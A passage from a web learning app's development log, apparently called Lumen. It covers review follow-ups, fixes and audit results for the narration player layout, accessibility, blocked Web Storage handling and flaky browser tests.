  (`{"top":-194,"bottom":241,"toolbar":113,"labelInside":false}`). At 667×375
  with 200% text it reached y 23, over the toolbar. At 320×568 a bookmark toast
  (bottom 403) overlapped the player (top 352).
- The narration live regions sat inside `<main>`, which App makes inert and
  `aria-hidden` while Settings, the phone menu or any App-level dialog is
  open: "messages while Settings or the menu covers the Reader: an
  interruption behind Settings is hidden from assistive technology".
- A lecture still playing after browser Back left the Reader said nothing
  when it failed: "a message after leaving the Reader: a failure after
  leaving the Reader showed no toast".
- The Listen panel on a failed sentence offered a fresh Read instead of the
  player's transport: "the panel on a failed sentence offers Read full
  lecture, Test voice". Read after a failure early in a lecture restarted
  from the top.
- From 741 to 980px wide (phone landscape, iPad portrait) the bottom
  navigation shows, but the player kept its desktop 25px offset, and the
  navigation covered the player's controls. At 200% text the navigation grows
  to 89px while the player's phone offset stayed 79px. The new case reported
  every button covered at 852×393, at 820×1180, and at 393×852 and 320×568
  with 200% text (for example "at 852×393 speaking, the bottom navigation
  covers Previous section, …, Stop narration"). axe `target-size` failed on 6
  player buttons at 852×393 in every theme ("partially obscured (smallest
  space is 44px by 15px)"). This predates the branch but hid the new message
  and Retry.
- Teaching Mode on a failed sentence showed no message, and its control read
  "Resume narration": "Teaching Mode's narration control does not offer
  Retry on a failed sentence"; `audit:a11y`'s new state "could not be
  scanned (Waiting for selector `.teach-footer .teach-narration-message`
  failed)".
- Minor: the Listen panel showed messages at 11.52px on phones; Retry's
  tooltip ("Replay this sentence") differed from its name; keyboard focus
  fell to `<body>` after Stop in the player (as on main); a toast failed axe
  `region` ("Some page content is not contained by landmarks", as on main);
  the blocked message said "Tap Play again", with no Play control
  (`ios: “Narration was blocked. Tap Play again and check that this iPhone or
  iPad is not in a restricted audio state.” names a Play control`), and the
  default failure read "Narration stopped (synthesis failed)."
- Not covered before: Retry and Next on a failed sentence re-arm a lapsed
  sleep timer, and Teaching Mode's control replays a failed sentence.

The fixes:

- The audit waits for the replayed sentence and for the message to clear
  (`waitForSpoken`, `waitUnannounced`); `failSentence` waits for a sentence
  to be playing.
- The lecture ends with `max(--reader-end-space, --audio-bar-space + 16px)`
  (`--reader-end-space` is the layout's own 100px, or 115px on phones), not
  both. The Reader measures `--audio-bar-space` and `--audio-bar-nav-space`
  (the bottom navigation's room plus 10px) on the root while the player
  shows, and up to 980px wide the player sits above the navigation however
  tall it is. Toasts and the selection toolbar keep above the player.
- A message in the player wraps to three lines at most, two on phones and
  one on screens 320px tall; the Listen panel shows it whole and the
  announcer reads it whole.
- `NarrationAnnouncer` in App, beside `ToastAnnouncer` and outside `<main>`,
  holds the two `.narration-live` regions. App routes each notice once, when
  it arrives: the sleep timer's is a toast; in the Reader the announcer reads
  it; after the learner left the Reader it is a toast; a tutor's own reading
  keeps its own display (`TUTOR_SPEECH_LABEL` now lives in `speech.js`). The
  three dialog background lists no longer need their `.narration-live`
  exclusion.
- The Listen panel shows Retry in place of Pause, with Previous, Next and
  Stop, while a failed sentence waits. Teaching Mode's control reads "Retry
  narration" with the Retry icon, and its footer shows the message.
- `.speech-popover .inline-warning` joins the 12px phone list; Retry's
  tooltip is its name; focus goes to Listen when the player leaves; a toast
  is a named region ("Notification"). `speechErrorMessage(code, platform,
  { retry })` says "Tap Retry to try it again" for a blocked or failed
  sentence where Retry exists (not a tutor's reading), no message names a
  Play control, and the default reads "This sentence could not be spoken
  (synthesis failed)."

How each is now checked:

- `audit:audio`: the Retry and Resume cases wait for the replay; the Next
  card case adds 320×568 at 200% text with the background message, 667×375
  and 852×393; new cases cover the player's place (the navigation at
  852×393, 820×1180, and 393×852 and 320×568 at 200% text, each button hit at
  its centre and bottom edge; the toolbar and the screen edge at 200% text
  in portrait and landscape; a toast above a player with a message),
  messages behind Settings and the phone menu (no `[inert]` or
  `aria-hidden` ancestor, and no repeat when Settings closes), a toast after
  browser Back, Retry in the Listen panel (with its 12px message), Retry and
  Next past the sleep deadline, and Teaching Mode's Retry and message; the
  failed-sentence case also checks tooltips and focus after Stop. Against
  the pre-fix branch build the new and extended cases fail as quoted above;
  "Retry and Next past the sleep deadline" passes there (the re-arm was
  already right) and fails against main, which has no Retry.
- `audit:a11y` adds three `STATES`: the failed sentence in phone landscape
  (852×393, once per theme), the sleep timer's toast, and Teaching Mode on a
  failed sentence. Against the pre-fix branch build they report 30
  failures: the 6 covered player buttons in each theme, the toast's `region`
  in each theme and width, and the Teaching Mode state in each theme and
  width.
- `speech.test.mjs` adds "narration errors name the Retry control only where
  it exists", which fails against the pre-fix branch on the iOS "Tap Play
  again" message. `themeContrast.test.mjs` pins the Teaching Mode message
  colour (`--teach-message-ink`) at 4.5:1 on its navy.

Gate on the rebased branch with these fixes (c60e3b1): `npm run check`
passed (`audit:ai` 582/582, `audit:ai-eval` 27 cases, hit@1 0.913). The
startup entry is 622,713 bytes and the route screens 688,121 bytes. The full
`npm run check:browser` passed all 13 suites on the first attempt with no
retries (`a11y` 114 axe runs with the empty allowlist, 7 screen states) at a
load average of about 25–36. `audit:audio` then passed twice more alone with
`LUMEN_BROWSER_RETRIES=0` (four passing runs of the fixed checks in all).

## Second review follow-up on 2026-09-29: read-aloud panel, player and themes (#97)

A second review of the branch build (dc2ff6f) reported these. Each was
reproduced against that build, served on a random port, with the reviewer's
probe (wheel-scroll to the end, `elementFromPoint` at the card's centre, then
a real touchscreen tap there) and the extended `audit:audio` cases:

- A regression in short phone landscape at 200% text. The lecture ended 16px
  above the player whatever the room, and the Next card (85px at 200% text)
  is taller than the strip between the reader toolbar and the player there,
  so its centre went under the toolbar and a tap on it did nothing. At
  568×320 speaking: `{"onCard":false,"hit":"reader-crumb","card":[61,146],"bar":[162,236],"toolbar":129,"visible":17,"whole":85}`;
  with the synthesis-failed message `"card":[56,141],"bar":[158,236]` and
  "a tap on the Next card's centre with the synthesis-failed message did not
  open the next lecture". At 667×375 with the background message:
  `{"onCard":false,"hit":"reader-crumb","card":[79,164],"bar":[180,291],"toolbar":129,"visible":35,"whole":85}`.
  On main the card's centre stays tappable there (card 120–205 under a
  player from y 174 at 568×320; main's player has no failed state). The
  branch's gate missed it: the Next card case covered landscape only at 1×
  text, and the player's-place case checked the player, not the card.
- The toast after leaving the Reader told the learner to "Tap Retry" or "Tap
  Resume", controls that screen does not have; opening the lecture again
  stops the old session (as on main). Quoted from `audit:audio`: "a failure
  after leaving the Reader names a control the screen does not show: “Error:
  This sentence could not be spoken (synthesis failed). Tap Retry to try it
  again.”", and the same for “Warning: Narration was interrupted. Tap Resume
  to replay the current sentence safely.” and “Warning: Playback paused when
  Lumen left the foreground. Tap Resume to replay the current sentence; Lumen
  will not start audio in the background.”
- Minor, as on main: the Listen panel's Previous and Next sentence buttons
  were 40×40 on phones, now also shown beside Retry: "at 320 px Listen panel
  controls under 44×44px: Previous narration sentence 40×40, Next narration
  sentence 40×40".
- The reviewer's gate run had `mermaid` pass only on retry at a load average
  of about 40–45; the branch changes no Mermaid code and it passed alone twice.

The fixes:

- The Reader measures `--audio-bar-end-space` beside `--audio-bar-space`:
  the last pagination card ends 16px above the player where it fits; where
  the strip between the reader toolbar and the player is shorter, the card
  fills it, at the toolbar if it fits and otherwise centred on it, so its
  centre is always visible. A `ResizeObserver` on the player, the navigation,
  the reading area and the pagination keeps it current. Portrait phones,
  tablets and desktop measure as before (desktop's end space is 99px instead
  of the 100px floor).
- In phone landscape (`max-width: 980px` and `max-height: 430px`) the player
  keeps its 44px buttons and 12px-and-up text but uses 4px block padding, a
  message at normal line height instead of 1.35, and a 4px gap above the
  bottom navigation (10px elsewhere; the Reader now measures the
  navigation's room and the stylesheet adds the gap). At 568×320 with 200%
  text 47px of the card shows (45px on main). The reviewer's probe hits the
  card at its centre and opens the next lecture on a real tap at 568×320,
  667×375, 852×393 and 932×430 at 1× and 2× text, 667×375 and 844×390 at
  1.5×, and 393×852 and 320×568 at 1× and 2×, speaking, failed and
  backgrounded; at 736×414 with 200% text its wheel scrolling stopped short
  (as in the reviewer's own run), and scrolling there by `scrollTop` the
  centre hit and the tap pass.
- Each notice carries `plain`, its message without the control it names.
  The toast after leaving the Reader is `plain` plus "Open the lecture to
  listen again." (Listen resumes a full lecture from its saved sentence).
- `.speech-controls .icon-button` joins the 44px phone and touch list.

How each is now checked:

- `audit:audio`'s "the Next card with the player visible" adds 667×375 at
  200% text with the background message and 568×320 at 200% text with a
  failed sentence, requires at least 40px of the card between the toolbar
  and the player (or all of it), and ends with a real touchscreen tap on the
  card's centre that must open the next lecture. Against dc2ff6f it fails as
  quoted above. A build with the measured end space but without the
  landscape player changes passes the centre test and fails the 40px one:
  "at 568×320 at 200% text only 33px of the Next card shows between the
  reader toolbar and the player" (29px with the message).
- "a message after leaving the Reader" now covers a failure, an
  interruption and a background pause, each from a fresh load: one toast,
  announced once, naming no Retry, Resume or Tap, and saying "Open the
  lecture to listen again." Against dc2ff6f all three fail as quoted above.
- "the Listen panel on a failed sentence" measures every panel transport
  control at 320 and 393 px (44×44 or more, no sideways scroll). Against
  dc2ff6f it fails as quoted above.
- Against origin/main (0c69d18), in a scratch copy of the audit that skips
  the main flow's #97 iOS-wording assertion, all three cases fail earlier:
  main's player has no Retry ("Waiting for selector `.audio-bar
  button[aria-label="Retry narration"]` failed") and main shows no toast
  after leaving the Reader ("a failure after leaving the Reader showed no
  toast").

Gate on the branch with these fixes (9af784b): `npm run check` passed
(`audit:ai` 582/582, `audit:ai-eval` 27 cases, hit@1 0.913). The startup
entry is 622,935 bytes (+222) and the route screens 688,842 bytes (+721),
with no budget raised. The full `npm run check:browser` passed all 13
suites on the first attempt with no retries (`a11y` 114 axe runs with the
empty allowlist, 7 screen states; `responsive` 478 checks) at a load
average of about 27–30; `mermaid` passed first time.

## Bugs reproduced on 2026-09-29: blocked Web Storage (#139)

Against main (0c69d18, and again at 01c7a89 after the read-aloud fixes #144
merged), built into a scratch directory and served the way `check:browser`
serves a build:

- With `window.localStorage` and `window.sessionStorage` getters that throw
  a SecurityError, as storage blocked by Safari's Block All Cookies, a
  managed policy or a sandboxed frame does, every route showed "Lumen could
  not render this screen": Home, Library, a lecture, Review, Notebook, the
  whiteboard, the AI studio and device evidence, each loaded fresh at
  393×852. A stack captured in the throwing getter named `readVaultConfig`
  in `syncIdentity.js`: its `storage = globalThis.localStorage` default
  parameter is evaluated before the function's `try`, and App calls it in
  its first render. `getDeviceId`, the tutor's quiz and practice state
  (`sessionStorage`) and the On-device Lite engine had the same default.
- With `getItem` and `removeItem` throwing a SecurityError and `setItem` a
  QuotaExceededError, the routes rendered, but the tutor engine choice reset
  to Mac local on a route change: nothing kept a preference the browser
  refused.
- `src/` held 29 direct `localStorage`/`sessionStorage` references in 13
  files, each guarded (or not) its own way.

`src/lib/safeStorage.js` is now the only code that names either store. It
looks the store up inside `try` on every call and never throws. Preferences
(the engine choice, the reader panel, recent searches, the local-model
disclosure, tutor drafts, quiz and practice state, device and vault
identity) use a store that keeps a refused change in memory for the visit.
Download consent and its revocation, the chunk-recovery marker, narration
positions, audio bookmarks, the IndexedDB fallback journal and the cross-tab
signals use a durable store with no memory copy that returns `false` for a
refused write, so each keeps its fail-closed behaviour (#96's bookmarks still
report "could not save the bookmark" and list as empty). Once a localStorage
access fails, or a probe write when Settings opens is refused, Settings shows
"This browser is not saving preferences on this device". The notice uses the
tested `--ai-warn` on `--gold-soft` pair and is announced once per visit.
(The review follow-up below changed when it says study data is saved and how
it is announced.)

How each is now checked:

- `src/lib/safeStorage.test.mjs` (part of `audit:ai`, so `npm run check`)
  covers the helper: a throwing accessor, a refusing store, injected and
  missing stores, the probe, and when a memory copy is and is not used. Its
  last case strips comments from every `src/` source and fails on any
  `localStorage` or `sessionStorage` outside the helper; on main's sources it
  lists all 29 references with file and line.
- `audit:storage-blocked`, a new `check:browser` suite, loads every route
  fresh at 393×852 and 1280×800 with the throwing accessor and then with the
  refusing store. It searches the library and sees the recent search kept,
  plays full-lecture narration through three sentences and bookmarks one (the
  toast says it could not be saved), creates and grades a review card, draws
  a whiteboard arrow and waits for IndexedDB to hold it, gets a Mac tutor
  answer after acknowledging the disclosure in the page, opens On-device
  Lite, and checks that the engine choice and an unsent Mac draft survive an
  engine switch and a route change. In Settings the notice must show, be
  announced once and not again on reopening, fit a 320 px phone at 200%
  text, and pass axe in Paper, Night and Contrast while a theme change still
  saves. A working-storage case must show no notice and keep the engine
  choice across a reload. On main: "#/home showed “Lumen could not render
  this screen” (SecurityError: The operation is insecure.)" for the throwing
  accessor and "the engine choice reset on a route change" for the refusing
  store, at both sizes. (The review follow-up below found that these route
  visits stayed in one document and that the control never reloaded; both
  now do.)
- `audit:storage` gains a case with IndexedDB failing and Web Storage
  refusing reads and writes: a save must reject as "Persistent browser
  storage is unavailable" and a read in the same session must still return it
  from the in-memory journal. Main passes it (its read threw into the
  journal's `catch`). A first version of this branch passed `undefined` as
  the "refused read" value, which selects the parameter's `null` default, so
  the journal read as empty; the case failed there with `undefined` instead of
  the saved record, and the journal now passes a Symbol.
- #96's checks are unchanged and pass: `narrationPositions.test.mjs`,
  `audioBookmarks.test.mjs`, and `audit:audio`'s throwing-storage cases.

Found and not fixed here: at 320 px with 200% text, Settings on main already
scrolls sideways by 9 px, because the backup password and sync passphrase
fields and their labels are wider than the drawer. The storage notice fits,
so the new audit measures the notice itself.

Budgets (`npm run size`, rebased onto 01c7a89): entry 622,803 bytes (main
622,935), the HTML loads 652,136 bytes of JavaScript (main 651,210; the
helper is one shared preloaded chunk), install 689,334 bytes in 41 files
(main 688,842), warm unchanged at 305,006. No budget changed.

Gate on the rebased branch: `npm run check` passed (`audit:ai` 590/590,
`audit:ai-eval` 27 cases, hit@1 0.913). The full `npm run check:browser`
passed all 14 suites (`storage-blocked` 72 s, `a11y` 114 axe runs with the
empty allowlist) at a load average of 26–105 from other work on the
machine. `workflow` passed only on retry: its first attempt timed out after
30 s waiting for `.reader-view` after opening an uploaded note (visual took
30 minutes in the same run). Rerun alone twice with `LUMEN_BROWSER_RETRIES=0` it
passed both times (364 s and 67 s) at a load average of 80–128.

## Review follow-up on 2026-09-29: blocked Web Storage (#139)

Reproduced against this branch's first version (da0c279), built into a
scratch directory and served the way `check:browser` serves a build:

- Under Chrome's own cookie blocking, set in a fresh profile
  (`default_content_setting_values.cookies = 2`, not an injected mock),
  `localStorage` throws a SecurityError and `indexedDB.open` fails with
  UnknownError. Opening Settings before any change showed the notice with
  "Notes, progress and reviews are saved separately and are not affected."
  and "Save status: saved", although nothing could be saved; the first change
  then failed with "Lumen cannot safely measure the existing workspace while
  durable storage is unavailable…". Save status starts as "saved", and
  `getData()` reads a blocked database as empty, so neither said anything
  about IndexedDB.
- In the same mode Export backup downloaded a valid backup, but the toast
  said "Backup failed: …": the export-date commit after the download shared
  the export's `catch`. The failed save advised "reduce local data", which
  cannot help storage that is blocked rather than full.
- A sync vault created with storage blocked lasted the visit, was gone after
  a reload, and a new device id was minted each visit; nothing said so.
- The notice's status region was inserted already filled in one frame
  (Settings is preloaded, so the click's effect committed before a frame),
  repeated the notice in the accessibility tree, and kept the study-data
  sentence after the visible notice dropped it.
- One refused large localStorage write (the fallback journal over the quota)
  kept the notice up for the visit while small preferences still saved: the
  probe returned early once any failure was recorded.
- The notice named "the AI engine" and "the reader panel"; the screen says
  "Tutor engine", and phones never save the reader panel.
- `audit:storage-blocked` reached its routes with hash-only `page.goto`
  calls, which stay in one document, so only the first route of each case was
  an entry point. Its working-storage control never reloaded: with
  `Storage.prototype.setItem` replaced by a no-op, its engine assertion still
  passed.
- The chunk-recovery fix for a throwing `sessionStorage` accessor had no
  check.

What changed:

- Settings runs `checkStudyDataStorage()` from `db.js`, a readwrite
  IndexedDB transaction that adds and removes a probe record, and says study
  data is saved only after it commits and while Save status is not "error".
- The status region is always rendered, empty; the notice goes in 250 ms
  after the checks and leaves 5 s later, and a notice that changed is never
  left there.
- `checkDeviceStorage()` always probes, so a failure that has passed clears.
- While settings are not saved, the sync card says sync needs this browser
  to save settings, Create sync vault and Join via a peer's file stay off,
  and the notice says cross-device sync is off. A vault created as its write
  is refused says it lasts this visit only.
- A failure after the backup download is a warning: "Backup verified with
  SHA-256 and downloaded. This browser could not record the export date, so
  Last export is unchanged." A `BUDGET_STATE_UNAVAILABLE` save error advises
  exporting a backup; the whiteboard's says the change stays until storage
  access recovers.
- The notice reads "Choices such as the tutor engine, recent searches and an
  unsent tutor question last until Lumen closes, and cross-device sync is
  off."

How each is now checked:

- `audit:storage-blocked`: `open()` leaves through `about:blank` and asserts
  that a marker set on the previous document is gone. A per-frame sampler
  started before Open settings requires the region that carries the notice
  to have been on screen empty in an earlier frame, and the region must
  empty again after the axe runs. With IndexedDB working the notice must say
  study data is saved; with a passphrase entered the sync card must warn and
  keep Create and Join off. A new case under Chrome's cookie blocking, at
  393×852 and 1280×800, first proves storage really is blocked, opens
  Settings before any change and requires no study-data sentence, requires
  sync off, loads every route as a new document at phone size, exports a
  backup and requires the file and a toast that says "downloaded" and not
  "Backup failed", then changes the theme and requires a toast that advises a
  backup (not reducing data), Save status "error" and still no study-data
  sentence. The working-storage control reloads for real, reads
  `lumen.ai.engine.v1` from `localStorage`, and requires Create and Join to
  work with a passphrase.
  On da0c279 every case fails: "the storage notice went into a status region
  that was never on screen empty, so it may not be announced" (throwing
  accessor at both sizes, refusing store and blocked site data at desktop),
  "the storage notice stayed in a status region after it was announced"
  (refusing store at phone), and "with IndexedDB blocked as well, Settings
  said study data is saved" (blocked site data at phone). With those
  assertions removed in scratch copies, the next ones fail there too: "the
  sync card let a vault be created or joined" in all six cases, then "a
  backup that downloaded was reported as “Error: Backup failed: …”", then
  "blocked storage was reported as full". With `setItem` a no-op, the new
  control fails with "the engine choice never reached localStorage"; the old
  control's engine assertion passed. On main (01c7a89) every blocked case,
  Chrome's cookie blocking included, fails with "#/home showed “Lumen could
  not render this screen”", and the refusing store with "the engine choice
  reset on a route change".
- `src/lib/safeStorage.test.mjs`: "a refused large write marks the status
  false only until a probe succeeds"; on da0c279 it fails with "the probe
  runs although an earlier access failed".
- `src/lib/chunkRecovery.test.mjs`: with a throwing `sessionStorage` getter
  and the default store, and with a store whose `setItem` returns `false`
  while an old marker still reads back, `schedule()` must return false with
  no reload. On main both return true and reload once.
- `audit:storage`: `checkStudyDataStorage()` is false when the database will
  not open or a transaction fails, true otherwise, and leaves no record.

Found and not fixed here: under Chrome's cookie blocking, Storage health
shows the browser's own message "Failed to execute 'keys' on 'CacheStorage':
An attempt was made to break through the security policy of the user agent."
That wording predates this branch; it is reachable now that the app runs in
this mode.

## Second review on 2026-10-22: blocked Web Storage (#139)

Re-verified against new builds of da0c279, the reviewed tip (d51a066) and
main (01c7a89), served the way `check:browser` serves a build:

- `audit:storage-blocked` passed on d51a066 (7 cases, 48 routes loaded as
  new documents, 56 s). On da0c279 every blocked case failed again on one of
  the new announcement or study-data assertions, but split differently from
  the run above: "never on screen empty" for the throwing accessor and
  Chrome's cookie blocking at phone size, "stayed in a status region after it
  was announced" for the throwing accessor at desktop and the refusing store
  at both sizes, and "said study data is saved" for Chrome's cookie blocking
  at desktop. Which of these a case hits first depends on frame timing (in
  the re-verification below, the "never on screen empty" sampler caught
  da0c279 in 11 of 16 runs); every blocked case fails either way. On main
  every blocked case failed, Chrome's cookie blocking included ("#/home
  showed “Lumen could not render this screen”"), and the refusing store lost
  the engine choice on a route change.
- A separate probe checked one behaviour at a time, so no failure could hide
  the next. On da0c279 at 393×852: the notice's status region was filled in
  the first sampled frame and still held the notice 7 s later; the notice
  named "the AI engine, the reader panel"; with a passphrase entered, Create
  sync vault and Join via a peer's file were enabled with no warning. Under
  Chrome's cookie blocking it also said study data is saved on the first
  open, said "Backup failed" for a backup that downloaded, advised "reduce
  local data" after a failed save, and kept the study-data sentence in the
  hidden region after the visible notice dropped it. On d51a066 each behaved
  as the follow-up above describes. With `Storage.prototype.setItem` a
  no-op, a same-URL `goto` (the old control) stayed in one document and still
  read `phone-local`; a real reload read `mac-local` with nothing stored,
  which the new control requires.
- The two new `chunkRecovery.test.mjs` cases fail against main's
  `chunkRecovery.js` ("a reload was scheduled although no recovery marker
  could be stored"), and the probe case of `safeStorage.test.mjs` fails
  against da0c279's helper ("the probe runs although an earlier access
  failed").

An independent re-verification then re-checked the twelve findings and the
issue's acceptance criteria against d51a066 with real interactions (every
route loaded as a new document 192 times across four sizes and six storage
modes, 48 axe runs on Settings, all clean): eleven findings were resolved
and C3, the latched notice, only partly. It found six more problems,
reproduced against d51a066:

- With IndexedDB blocked as well, Settings knew its probe had failed but
  said only that preferences were not saved, and Save status read "saved"
  until the first save failed.
- What remained of C3: in a nearly full store, the budget-ledger mirror
  that `db.js` writes on every save was refused, and each refusal turned the
  notice on and locked Create and Join until Settings was reopened, although
  small preferences still saved.
- "last until Lumen closes" was wrong: a reload loses those choices too, and
  iOS reloads background tabs and Home Screen apps on its own.
- The sync warning and the vault toast said this browser was "not saving
  settings", but Settings choices such as the theme and text size are saved
  (in IndexedDB).
- Three fixes had no check: the toast that says a new vault lasts this visit
  only, the whiteboard's "until storage access recovers" wording, and the
  status region never keeping a sentence the visible notice dropped.
- The follow-up above ties each da0c279 case to the assertion it failed
  first, which depends on frame timing (see the rerun above).

What changed:

- `safeStorage.js`: a refused write or removal only returns `false` to its
  caller. A store that cannot be reached or read, and the probe Settings runs
  on every open, set the device status, so a store that refuses every write
  (old private browsing) is still found.
- `syncIdentity.js` gains `vaultMembershipStored()`, which reads past the
  session's memory copy. Creating a vault uses it instead of the device
  status, and joining one through a peer's file now adds, when the browser
  refused the membership, "This browser did not save the vault membership,
  so this device leaves the vault when Lumen is closed or reloaded."
- Settings says "Notes, progress and reviews are not being saved either, so
  export a backup before closing or reloading Lumen." when its IndexedDB
  probe fails or Save status is "error", shows Save status "error" once the
  probe has failed, and runs the probe again whenever Save status changes,
  so a passing failure does not stick.
- The notice says choices "last only until Lumen is closed or reloaded";
  the sync card says "Sync is off because this browser would not keep this
  device's vault membership…"; the vault toast says the browser "did not
  save it".

How each is now checked:

- `safeStorage.test.mjs`: the refused-large-write case now requires the
  status to stay true (changed on purpose; on d51a066 it fails with "a
  refused large write does not say small preferences are not saved"); a
  store that refuses every write must be reported by the probe and not by
  the write (on d51a066: "one refused write does not decide the device
  status"); a write through a throwing accessor must still report it.
  `syncIdentity.test.mjs` (new): a vault kept only in memory is not a stored
  membership, a stored one is, and only the same vault counts.
- `audit:storage-blocked` gains:
  - under Chrome's cookie blocking, "not being saved either" in the notice
    and the announcement and Save status "error" on the first open, the same
    sentence after the failed save, and at phone size a drawn arrow whose
    error says "until storage access recovers", not "reduce local data";
  - with IndexedDB working, no such sentence and no "error";
  - "IndexedDB failing after Settings opens": the announcement says study
    data is saved, then every IndexedDB transaction throws and a theme change
    fails. A per-frame sampler requires that no status region keeps "saved
    separately" once the visible notice drops it; a run that lands after the
    announcement's 5 s is repeated on a new document (at most three times),
    so the check cannot pass without testing;
  - "nearly full store" (values over 64 characters refused): after a theme
    change, with the ledger mirror shown to be refused, no notice and sync
    on; Create sync vault says it lasts this visit only, the vault is gone
    after a reload, and joining through a peer's file says the membership
    was not saved;
  - the working-storage control creates a vault, leaves it and joins a
    peer's vault, with neither toast saying it lasts this visit only and the
    joined vault in `localStorage`.

  Against d51a066 the extended audit fails in eight of its nine cases (nine
  of ten with the recovery case added below): the cookie cases and
  "IndexedDB failing after Settings opens" lack "not being saved either",
  the nearly full store shows the notice, and the throwing and refusing
  cases show the old sync wording; the control passes. Against
  da0c279, scratch copies that skip the earlier steps failing there for
  other findings show each new check failing on its own: "a status region
  kept saying study data is saved after the notice dropped it (19 of 46
  frames)", "a vault the browser did not store was reported as lasting",
  "joining a vault the browser did not store was reported as lasting", and
  "blocked storage was reported to the whiteboard as full". Six mutant
  builds of the new tip each fail the matching case: the stale-text guard
  removed (43 of 44 frames), a create toast that always reports a lasting
  vault, no join note, a refused write setting the status again, a failed
  probe not counted as lost study data, and Save status left at "saved".

A second re-verification of cb792cd confirmed each of these fixed, with
its check failing on the pre-change build, and found that the twelve
findings and the acceptance criteria still hold (its copy of the extended
audit also passed at 320×568 and 393×852 with 200% text and at 852×393). It
found two more, fixed here:

- After its toast, the sync card showed a vault the browser had refused like
  a lasting one, with Export enabled. The card now says "This browser is not
  keeping this vault membership, so this device leaves the vault when Lumen
  is closed or reloaded." while that is true. The nearly full store case
  requires it for a created and a joined vault once the toasts are
  dismissed, and the working-storage control requires no such note; on
  cb792cd it fails with "once its toast had gone, nothing said the new vault
  lasts this visit only".
- Nothing checked that Settings' study-data probe runs again when Save
  status changes. A new case, "IndexedDB recovering after Settings opens",
  makes IndexedDB refuse while Settings opens and then work again: once a
  theme change has landed, the notice must say "saved separately" and Save
  status "saved". With the probe running only once (its old dependencies)
  it fails with "after IndexedDB recovered and a save landed, Settings still
  said study data is not being saved (Save status "error")"; on d51a066 it
  fails earlier, with no "not being saved" sentence.

Budgets (`npm run size` on cbd4089): entry 623,582 bytes (main 622,935;
126,418 headroom), the HTML loads 653,122 bytes of JavaScript (main 651,210),
install 690,571 bytes in 41 files (main 688,842; 209,429 headroom), warm
unchanged at 305,006. No budget changed.

Gate on 2026-10-22 at cbd4089, which also covers the first follow-up above
(its gate was interrupted when the work paused): `npm run check` passed
(`audit:ai` 598/598, `audit:ai-eval` 27 cases, hit@1 0.913). The full
`npm run check:browser` passed all 14 suites on the first attempt with no
retries (`storage-blocked` 10 cases and 53 routes in 61 s, `a11y` 114 axe runs
with the empty allowlist, `responsive` 478 checks and 367 controls) at a
load average of about 6–14. An earlier run on cb792cd, while the machine was
swapping heavily (about 10 GB of swap in use, load average up to 113),
failed `phone-ai-ui`, `mermaid`, `chunks`, `storage-blocked`, `responsive`
and `a11y` on timeouts (navigation, DevTools protocol and selector waits,
`storage-blocked` taking 71 minutes for two attempts against about a
minute alone); it stopped during the `a11y` retry, and every one of those
suites passed on its first attempt in the run above.

## Flaky browser audits on 2026-10-22: waiting for real state (#138)

Two suites failed a first attempt in CI and passed on retry, both under
load:

- `audit:review` during the #96 gate, at a load average of about 13–16:
  "thin-history calibration did not refuse with the typed reason". The
  optimizer's lazily loaded chunk came back from the service worker as HTTP
  400, `vite:preloadError` fired and chunk recovery reloaded the page under
  the audit. Browsers open connections before they need them; Node timed an
  unused one out after the 15 s header timeout and the server's
  `clientError` handler wrote `400 Bad Request` into it, which Chrome read as
  the answer to the chunk request it later sent there. `answerClientError`
  now closes a connection that never sent a byte without writing anything; a
  request that stalled part-way gets 408, oversized headers 431 and
  malformed input 400. `server/ai/server.test.mjs` covers plain and TLS
  connections, and both tests fail against the old handler (`actual:
  'HTTP/1.1 400 Bad Request\r\nConnection: close\r\n\r\n'`).
- `audit:a11y` in CI for #142: on Settings, axe measured `span > code` in
  the middle of a theme switch (Paper's `#566078` on Night's `#252e3f`,
  2.16:1; Night's `#b8bdca` on Contrast's `#f2f2f2`, 1.67:1). A switch starts
  its transitions in waves, since a child's inherited colour changes only
  once its parent's transition has ended, and the old `settle()` waited on
  one snapshot of `document.getAnimations()`. `scripts/audit_waits.mjs` now
  waits until no transition has run for three frames and sample colours
  equal the new theme's tokens (`waitForTheme`); a deadline is a named
  finding, not a measurement taken mid-switch.

The same branch replaced the sleeps before positive checks in the
annotation, audio, controls, cross-tab, tutor, On-device Lite, review and
workflow audits with waits on stored or rendered state (`pollValue`,
`settled`, mock streams held until the audit has read them). Sleeps that
bound a check that something must not happen are kept.

Found while verifying the branch, each reproduced and then fixed:

- `audit:phone-ai-ui` failed 1 of 10 loaded runs: "Answer ready did not
  move focus to the new On-device answer". Instrumented runs showed why.
  The pill sits on the dock's measured height, which updates a frame after
  the question box changes: when the answer lands, its question leaves the
  box (72 to 48 px) and the pill drops 24 px (y 579–623 to 603–647).
  `page.click` had measured the centre in the pill's first frame (y 601) and
  pressed after the drop, on the page 2 px above it, so focus stayed on the
  body. Measuring at once and pressing three frames later failed 2 of 3 runs
  the same way; `page.locator(".phone-tutor__jump").click()`, which presses
  once the pill holds still for two frames, pressed it in 5 of 5. Both pill
  taps in that check now use the locator. The Mac tutor's pill is placed
  inside its composer, so it moves in the same layout and is unaffected.
- An independent review of the branch reported these, each confirmed:
  - The conversation scroller's "scrolling back to the end resumes
    following" waited for one new delta, about 90 px of growth against a
    160 px tolerance. Against a build whose wide scroller never resumes
    following, the branch's `audit:ai-ui` passed end to end; the fixed audit
    fails: "scrolling back to the end did not resume following:
    {"gap":427,"streaming":true}". Held slow streams can now drip a
    paragraph every 60 ms until released, so "stays there" keeps its 700 ms
    window, following is judged after 320 px of growth, and neither long
    stream can end before its checks.
  - The new server tests waited for `close` with no timeout, so a server
    that stopped closing idle sockets would have hung `npm run check`. With
    a handler that leaves sockets open, both now fail in about 5 s with
    "(the server left the connection open)". The TLS client also verifies
    the test's throwaway certificate instead of skipping verification.
  - The cross-tab idle baseline absorbed any rewrites that settled within
    10 s. At most one revision may now follow the second tab's Recent write;
    six measured runs had none.
  - The review audit's waits for the stored lab miss and its deletion now
    assert what they waited for instead of falling through.
  - Not changed: the reviewer read the clipping Undo check as weakened,
    because the debounced Delete and Undo usually share one save. A build
    whose Undo appends the clipping at the end passes both the branch's
    check and a variant that reads the first save after the Undo, as
    main's 700 ms sleep did: `mergeProfileVersions` returns the two
    clippings in the same order whichever position Undo used, so stored
    order cannot show where Undo put it.

Verification. Each touched suite ran repeatedly with
`LUMEN_BROWSER_RETRIES=0`. First pass, at ebabce7, two suites at a time
beside the machine's own workload and a production-build loop that ran
whenever the 1-minute load average was below 24 (it ran about 30% of the
time; the two suites and the workload held the load above 24 for the rest).
The 1-minute load was 10–60, median 30. Results: `a11y` 20/20, `review`
